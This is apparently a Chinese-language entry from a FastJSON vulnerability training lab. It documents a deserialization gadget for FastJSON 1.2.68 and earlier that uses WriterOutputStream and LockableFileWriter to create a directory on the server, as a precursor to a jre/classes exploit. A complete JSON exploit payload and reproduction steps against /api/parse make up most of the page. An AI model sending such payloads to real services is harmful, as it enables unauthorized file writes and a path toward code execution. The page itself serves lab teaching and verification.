---
id: v168-lockable-dir
title: LockableFileWriter 创建目录
category: FastJSON <=1.2.68 文件读写
navLabel: 创建目录
navOrder: 20
learnOrder: 34
difficulty: 入门
affected: 原始场景
scenario: v168-lockable-dir
businessEndpoint: /api/parse
businessField: prefs
summary: 知识库中 jre/classes 利用前置需要先创建目录。当前靶场只验证目录创建副作用；本轮在 1.2.47 上未产生新的目录 proof，因此 47 页面不点亮，仅保留预览。
source: 1.0.0
versions: <=1.2.68
---

# LockableFileWriter 创建目录

## 概述
知识库中 jre/classes 利用前置需要先创建目录。当前靶场只验证目录创建副作用；本轮在 1.2.47 上未产生新的目录 proof，因此 47 页面不点亮，仅保留预览。

## 场景信息
- 版本：1.2.68 实测
- JDK：8
- 目标：/jsp-safe/hello.jsp

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "@type":"java.lang.AutoCloseable",
  "@type":"org.apache.commons.io.output.WriterOutputStream",
  "writer":{"@type":"org.apache.commons.io.output.LockableFileWriter","file":"<LEGACY_PROJECT_ROOT>/poc-temp/write/v168-lockable-existing.txt","encoding":"UTF-8","append":true,"lockDir":"<LEGACY_PROJECT_ROOT>/poc-temp/write/lockable-created-dir"},
  "charset":"UTF-8",
  "bufferSize":8193,
  "writeImmediately":true
}
```

## 说明
本篇由 1.0.0 原项目场景「LockableFileWriter 创建目录」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`v168-lockable-dir`
- 默认端点：`/api/parse`
